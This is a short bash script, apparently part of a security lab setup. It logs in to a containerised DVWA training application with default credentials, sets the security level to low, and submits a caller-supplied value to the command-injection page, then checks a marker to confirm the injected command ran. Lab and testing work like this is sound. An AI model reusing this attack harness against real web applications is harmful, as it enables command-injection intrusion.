#!/usr/bin/env bash
# Usage: dvwa_exec.sh IP_FIELD MARKER. Logs in to DVWA (low security) from gd-kali, then posts
# ip=$1 to the command-injection page. $1 stays one argv item (no nested shell).
set -euo pipefail
[ "$#" -eq 2 ] || { echo "usage: $0 IP_FIELD MARKER" >&2; exit 2; }
VM=gd-lab

limactl shell "$VM" -- sudo docker exec gd-kali sh -c '
set -e
C=/tmp/dvwa.cookies; rm -f $C
tok(){ grep -oP "user_token. value=.\K[a-f0-9]+"; }
T=$(curl -s -m 30 -c $C http://gd-dvwa/login.php | tok)
curl -s -m 30 -b $C -c $C -d "username=admin&password=password&Login=Login&user_token=$T" http://gd-dvwa/login.php -o /dev/null
T=$(curl -s -m 30 -b $C -c $C http://gd-dvwa/setup.php | tok)
curl -s -m 30 -b $C -c $C -d "create_db=Create+%2F+Reset+Database&user_token=$T" http://gd-dvwa/setup.php -o /dev/null
T=$(curl -s -m 30 -c $C http://gd-dvwa/login.php | tok)
curl -s -m 30 -b $C -c $C -d "username=admin&password=password&Login=Login&user_token=$T" http://gd-dvwa/login.php -o /dev/null
T=$(curl -s -m 30 -b $C -c $C http://gd-dvwa/security.php | tok)
curl -s -m 30 -b $C -c $C -d "security=low&seclev_submit=Submit&user_token=$T" http://gd-dvwa/security.php -o /dev/null
'

resp=$(limactl shell "$VM" -- sudo docker exec gd-kali curl -s -m 90 \
  -b /tmp/dvwa.cookies -c /tmp/dvwa.cookies \
  --data-urlencode "ip=$1" --data-urlencode "Submit=Submit" \
  http://gd-dvwa/vulnerabilities/exec/)
printf '%s' "$resp" | grep -qF "ref-$2" || { echo "FAIL: response lacks ref-$2 (command did not run)" >&2; exit 1; }
